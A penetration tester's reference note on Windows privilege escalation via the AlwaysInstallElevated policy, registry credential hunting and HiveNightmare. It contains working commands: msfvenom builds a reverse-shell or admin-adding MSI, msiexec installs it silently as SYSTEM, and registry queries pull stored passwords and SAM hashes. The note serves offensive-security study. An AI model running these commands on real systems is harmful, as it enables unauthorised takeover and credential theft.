---
tags: [privesc-windows]
---
# AlwaysInstallElevated & Registry Privesc

> A specific registry misconfiguration that lets *any* user install MSI packages as SYSTEM. When present, it's
> a trivial, reliable SYSTEM.
> Related: [[Windows PrivEsc MOC]] · [[Service Exploits]] · [[Credential Hunting Windows]]

## AlwaysInstallElevated
When both of these registry values are `1`, Windows Installer runs `.msi` packages with **SYSTEM** privileges
regardless of who launches them — a policy meant for software deployment, disastrous when left on.

### Check
```cmd
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```
**Both must return `0x1`.** (PowerUp / winPEAS flag this automatically.)

### Exploit
```bash
# On Kali — build a malicious MSI:
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=443 -f msi -o evil.msi
# (or an MSI that adds you to admins:)
msfvenom -p windows/x64/exec CMD="net localgroup administrators <user> /add" -f msi -o add.msi
```
Transfer it (→ [[File Transfers]]), start a listener, then on target:
```cmd
msiexec /quiet /qn /i C:\Temp\evil.msi        :: installs as SYSTEM → your payload runs as SYSTEM
```

## Other registry-based privescs
- **Autologon credentials** — plaintext creds for auto-login:
  ```cmd
  reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
  reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
  ```
  → [[Credential Hunting Windows]]
- **Weak service registry ACLs** — edit `ImagePath` to run your binary as the service account.
  → [[Service Exploits]]
- **Passwords stashed in the registry** — broad grep:
  ```cmd
  reg query HKLM /f password /t REG_SZ /s
  reg query HKCU /f password /t REG_SZ /s
  ```
- **Putty/WinSCP/VNC stored sessions** in `HKCU` — saved (sometimes weakly-encrypted) creds.

## SAM/SYSTEM via registry (HiveNightmare / SeriousSAM — CVE-2021-36934)
On vulnerable builds, non-admins can read the SAM/SYSTEM/SECURITY hives from shadow copies → dump local hashes:
```cmd
icacls C:\Windows\System32\config\SAM         :: if BUILTIN\Users has (R) → vulnerable
```
Then copy hives from a VSS snapshot and run secretsdump offline. → [[Credential Hunting Windows]]

## Pitfalls  #rabbit-hole
- Only **one** of the two AlwaysInstallElevated keys set → not exploitable. Need *both* HKCU and HKLM = 1.
- Wrong MSI architecture → `msiexec` errors. Match x86/x64 to the host.
- Chasing registry password greps that return only benign strings — verify any hit is a real credential.
